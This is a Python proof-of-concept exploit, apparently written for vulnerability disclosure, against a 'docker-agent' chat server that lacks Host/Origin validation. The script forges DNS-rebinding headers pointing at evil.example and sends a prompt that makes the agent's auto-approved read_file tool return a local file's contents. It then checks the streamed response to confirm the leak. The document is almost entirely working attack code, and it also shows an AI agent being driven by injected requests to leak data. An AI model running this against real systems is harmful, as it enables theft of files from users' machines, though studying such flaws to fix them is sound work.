#!/usr/bin/env python3
"""docker-agent serve chat: missing Host/Origin validation -> DNS-rebinding file read.

Simulates the post-rebinding browser request: the TCP peer is loopback while the Host and
Origin belong to the attacker domain and Content-Type is text/plain. A stock server still
accepts the request, drives the agent, auto-approves the read-only read_file tool and
returns the file content in the SSE response.

Usage:
    python exp.py --port 8099 [--proxy http://127.0.0.1:8083] [--file PATH]
"""
import argparse, http.client, json, sys

CANARY = "DOCKER_AGENT_REBIND_CANARY_20261127"

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--port", type=int, default=8099)
    ap.add_argument("--proxy", default="")
    ap.add_argument("--host", default="evil.example")
    ap.add_argument("--file", default=r"C:\Users\Public\docker_agent_proof.txt")
    args = ap.parse_args()

    body = json.dumps({
        "model": "root",
        "stream": True,
        "messages": [{"role": "user", "content": "Read " + args.file + " and print its exact contents."}],
    })
    path = "/v1/chat/completions"
    host_header = "%s:%d" % (args.host, args.port)

    if args.proxy:
        from urllib.parse import urlparse
        u = urlparse(args.proxy)
        conn = http.client.HTTPConnection(u.hostname, u.port or 8083, timeout=120)
        url = "http://127.0.0.1:%d%s" % (args.port, path)
    else:
        conn = http.client.HTTPConnection("127.0.0.1", args.port, timeout=120)
        url = path

    conn.putrequest("POST", url, skip_host=True)
    conn.putheader("Host", host_header)
    conn.putheader("Origin", "http://" + host_header)
    conn.putheader("Sec-Fetch-Site", "same-origin")
    conn.putheader("Content-Type", "text/plain")
    conn.putheader("Content-Length", str(len(body)))
    conn.endheaders(body.encode())

    resp = conn.getresponse()
    try:
        data = resp.read().decode("utf-8", "replace")
    except http.client.IncompleteRead as e:
        data = (e.partial or b"").decode("utf-8", "replace")

    print("[*] simulated rebinding request: Host=%s Origin=http://%s" % (host_header, host_header))
    print("[*] status=%s content-type=%s" % (resp.status, resp.getheader("Content-Type")))
    print("[*] response bytes=%d" % len(data))
    for line in data.splitlines():
        if line.startswith("data: ") and "content" in line:
            print(line[:400])

    if resp.status in (401, 403):
        print("[!] RESULT=AUTH_BLOCKED")
        sys.exit(2)
    if resp.status != 200:
        print("[!] RESULT=HTTP_%d" % resp.status)
        sys.exit(4)
    if "FILE_CONTENT_BEGIN" in data:
        print("[+] read_file output returned to the forged-origin request")
        print("RESULT=DNS_REBIND_FILE_READ_CONFIRMED")
        sys.exit(0)
    print("[!] RESULT=NO_FILE_CONTENT")
    sys.exit(3)

if __name__ == "__main__":
    main()
